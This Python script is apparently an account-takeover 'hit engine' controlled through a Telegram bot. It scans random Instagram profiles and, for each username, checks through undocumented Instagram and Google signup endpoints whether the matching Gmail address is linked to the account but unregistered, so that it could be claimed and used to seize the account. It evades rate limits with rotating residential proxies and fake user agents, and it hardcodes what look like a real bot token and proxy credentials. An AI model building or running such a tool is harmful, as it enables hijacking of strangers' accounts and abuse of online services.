import sys
import os
import time
import random
import json
import re
import requests
import threading
import uuid
import secrets
import base64
import httpx
import telebot
import string
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
from user_agent import generate_user_agent

# ==========================================
# ⚙️ CONFIGURATION (EDIT HERE)
# ==========================================
BOT_TOKEN = "8806892708:AAGY7WrwErKDDSpIh8llKnTcXVTYkMYjQnE"   # <--- Yahan Bot Token daalo
CHAT_ID = "8711304128"       # <--- Yahan Chat ID daalo
THREADS = 30                        # <--- Threads (Phone ke liye 20-30 best hai)
# ==========================================

# ─── PROXY CONFIG ───
PROXY_HOST = "resipro.bartproxies.com"
PROXY_PORT = "5555"
PROXY_USER = "pkg-res1-country-SG"
PROXY_PASS = "6g82p7478kikcput"

def get_proxies():
    session_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
    user_with_session = f"{PROXY_USER}-session-{session_id}"
    proxy_url = f"http://{user_with_session}:{PROXY_PASS}@{PROXY_HOST}:{PROXY_PORT}"
    return {"http": proxy_url, "https": proxy_url}

# ─── TELEGRAM BOT INIT ───
bot = telebot.TeleBot(BOT_TOKEN)

hits = 0
good = 0
bad = 0
start_ts = time.time()
_engine_running = True
_display_lock = threading.Lock()
_file_lock = threading.Lock()

def format_uptime():
    sec = int(time.time() - start_ts)
    m, s = divmod(sec, 60)
    h, m = divmod(m, 60)
    return f"{h:02d}:{m:02d}:{s:02d}"

# ─── TELEGRAM COMMANDS ───
@bot.message_handler(commands=['start', 'help'])
def cmd_start(message):
    bot.reply_to(message, "🤖 **KIWI Hit Engine Running**\n\nCommands:\n`/stats` - Live Stats\n`/hits` - Last 5 Hits", parse_mode="Markdown")

@bot.message_handler(commands=['stats', 'log'])
def cmd_stats(message):
    msg = (
        f"📊 **KIWI ENGINE STATUS** 📊\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ **Uptime:** `{format_uptime()}`\n"
        f"🟢 **GOOD:** `{good}`\n"
        f"🌹 **HITS:** `{hits}`\n"
        f"🔴 **BAD:** `{bad}`\n"
        f"🧵 **Threads:** `{THREADS}`\n"
        f"🌐 **Proxy:** `Active`\n"
        f"━━━━━━━━━━━━━━━━━━━━━━"
    )
    bot.reply_to(message, msg, parse_mode="Markdown")

@bot.message_handler(commands=['hits'])
def cmd_hits(message):
    try:
        with open('hits.txt', 'r', encoding='utf-8') as f:
            lines = f.readlines()[-5:]
        if not lines: return bot.reply_to(message, "❌ Abhi tak koi hit nahi mila.")
        bot.reply_to(message, "💎 **Recent Hits** 💎\n\n" + "".join(lines), parse_mode="Markdown")
    except FileNotFoundError:
        bot.reply_to(message, "❌ Hits file abhi nahi bani.")

# ─── GOOGLE CHECKER ───
class GoogleChecker:
    def __init__(self):
        self.yy = 'azertyuiopmlkjhgfdsqwxcvbn'
        threading.Thread(target=self._refresh_token, daemon=True).start()

    def _generate_ua(self):
        return generate_user_agent()

    def _refresh_token(self):
        while _engine_running:
            try:
                n1 = ''.join(random.choice(self.yy) for _ in range(random.randrange(6, 9)))
                n2 = ''.join(random.choice(self.yy) for _ in range(random.randrange(3, 9)))
                host = ''.join(random.choice(self.yy) for _ in range(random.randrange(15, 30)))
                headers = {
                    "accept": "*/*", "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
                    "content-type": "application/x-www-form-urlencoded;charset=UTF-8", "google-accounts-xsrf": "1",
                    "user-agent": self._generate_ua(),
                }
                res1 = requests.get('https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB', headers=headers, timeout=10, proxies=get_proxies())
                tok = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text)
                if tok:
                    tl = tok.group(2)
                    cookies = {'__Host-GAPS': host}
                    headers2 = {
                        'authority': 'accounts.google.com', 'accept': '*/*',
                        'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'google-accounts-xsrf': '1',
                        'origin': 'https://accounts.google.com', 'user-agent': self._generate_ua(),
                    }
                    data = {
                        'f.req': f'["{tl}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                        'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
                    }
                    response = requests.post('https://accounts.google.com/_/signup/validatepersonaldetails', cookies=cookies, headers=headers2, data=data, timeout=10, proxies=get_proxies())
                    if '",null,"' in response.text: tl = response.text.split('",null,"')[1].split('"')[0]
                    host = response.cookies.get('__Host-GAPS', host)
                    with open('tl.txt', 'w') as f: f.write(tl + '//' + host + '\n')
                    time.sleep(random.uniform(8, 20))
                    continue
            except: pass
            time.sleep(random.uniform(5, 12))

    def check_availability(self, email):
        if '@' in email: email = email.split('@')[0]
        for _ in range(3):
            try:
                with open('tl.txt', 'r') as f:
                    line = f.read().strip()
                    if not line: continue
                    tl, host = line.split('//')
            except:
                time.sleep(2)
                continue

            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com', 'accept': '*/*',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com', 'user-agent': generate_user_agent(),
            }
            data = f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&cookiesDisabled=false'
            try:
                response = requests.post('https://accounts.google.com/_/signup/usernameavailability', params={'TL': tl}, cookies=cookies, headers=headers, data=data, timeout=8, proxies=get_proxies())
                if '"gf.uar",1' in response.text: return 'good'
                elif '400' in response.text: time.sleep(1); continue
                else: return 'bad'
            except: return 'bad'
        return 'bad'

# ─── INSTAGRAM CHECKER ───
class InstagramChecker:
    def __init__(self):
        self.session = requests.Session()
        self.csrf, self.lsd = None, None
        self.lock = threading.Lock()

    def _ensure_tokens(self):
        with self.lock:
            if self.csrf and self.lsd: return True
        try:
            headers = {'User-Agent': generate_user_agent(), 'x-ig-app-id': "936619743392459"}
            response = self.session.get('https://www.instagram.com/', headers=headers, timeout=15, proxies=get_proxies())
            if response.status_code == 200:
                csrf = response.cookies.get('csrftoken', '')
                match = re.search(r'"LSD",\[\],\{"token":"([^"]+)"\}', response.text)
                lsd = match.group(1) if match else None
                if csrf and lsd:
                    with self.lock: self.csrf, self.lsd = csrf, lsd
                    return True
        except: pass
        return False

    def _check_bloks(self, email):
        url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
        payload = {
            'params': json.dumps({"client_input_params": {"search_query": email}}),
            'bk_client_context': "{\"bloks_version\":\"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b\",\"styles_id\":\"instagram\"}",
            'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
        }
        headers = {'User-Agent': "Instagram 320.0.0.34.109 Android", 'x-ig-app-id': "567067343352427"}
        try:
            resp = requests.post(url, data=payload, headers=headers, timeout=12, proxies=get_proxies())
            return email in resp.text
        except: return False

    def check_email(self, email):
        return self._check_bloks(email)

    def get_user_data(self, user_id):
        if not self._ensure_tokens(): return None
        with self.lock: csrf, lsd = self.csrf, self.lsd
        variables = {"id": str(user_id), "enable_integrity_filters": True}
        payload = {'lsd': lsd, 'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery', 'variables': json.dumps(variables), 'doc_id': "26672929172408668"}
        headers = {'User-Agent': generate_user_agent(), 'x-ig-app-id': '936619743392459', 'x-fb-lsd': lsd, 'x-csrftoken': csrf}
        try:
            response = self.session.post("https://www.instagram.com/api/graphql", headers=headers, data=payload, timeout=12, proxies=get_proxies())
            if response.status_code == 200:
                user = response.json().get('data', {}).get('user')
                if user and user.get('username'): return user
        except: pass
        return None

# ─── REPORT MANAGER ───
class ReportManager:
    def __init__(self, token, chat_id): self.token, self.chat_id = token, chat_id

    def send_telegram(self, msg):
        try: requests.post(f"https://api.telegram.org/bot{self.token}/sendMessage", json={"chat_id": self.chat_id, "text": msg, "parse_mode": "HTML"}, timeout=10)
        except: pass

    def save_to_file(self, msg):
        with _file_lock:
            with open('hits.txt', 'a', encoding='utf-8') as f: f.write(f'{msg}\n')

    def format_result(self, data):
        username = data.get('username', '')
        email = data.get('email', f"{username}@gmail.com")
        return (
            f"⧫━━━━━━━━━━━━━━━━━━━━━━━━⧫\n"
            f"  ◉ <b>KIWI X GODS HIT</b> ◉\n"
            f"⧫━━━━━━━━━━━━━━━━━━━━━━━━⧫\n"
            f"  🦇 <b>User</b>       ▹ @{username}\n"
            f"  🦇 <b>Email</b>      ▹ <code>{email}</code>\n"
            f"  🦇 <b>Followers</b>  ▹ {data.get('follower_count', 0):,}\n"
            f"⧫━━━━━━━━━━━━━━━━━━━━━━━━⧫\n"
            f"  ⟁ <a href='https://instagram.com/{username}'>Open Profile</a>"
        )

reporter = ReportManager(BOT_TOKEN, CHAT_ID)
google = GoogleChecker()
insta = InstagramChecker()

def process_user():
    global hits, good, bad
    while _engine_running:
        try:
            user_id = random.randint(2500000000, 21254029834)
            user_data = insta.get_user_data(user_id)
            if not user_data: 
                time.sleep(random.uniform(0.05, 0.15))
                continue

            username = user_data.get('username')
            if not username: continue
            email = f"{username}@gmail.com"

            if insta.check_email(email):
                with _display_lock: good += 1
                print(f"🟢 Good: {email}")
                
                if google.check_availability(email) == 'good':
                    with _display_lock: hits += 1
                    print(f"🔥 HIT: {email}")
                    
                    profile = {'username': username, 'email': email, 'follower_count': user_data.get('follower_count') or 0}
                    telegram_msg = reporter.format_result(profile)
                    reporter.save_to_file(re.sub(r'<[^>]+>', '', telegram_msg))
                    reporter.send_telegram(telegram_msg)
            else:
                with _display_lock: bad += 1

            time.sleep(random.uniform(0.05, 0.15))
        except Exception: 
            time.sleep(random.uniform(0.1, 0.2))

def start_engine():
    print("🚀 Engine Started with Proxies...")
    with ThreadPoolExecutor(max_workers=THREADS) as executor:
        for _ in range(THREADS): executor.submit(process_user)

if __name__ == "__main__":
    threading.Thread(target=start_engine, daemon=True).start()
    print("🤖 Bot Polling Started...")
    try: 
        bot.infinity_polling(timeout=20, long_polling_timeout=15)
    except KeyboardInterrupt: 
        _engine_running = False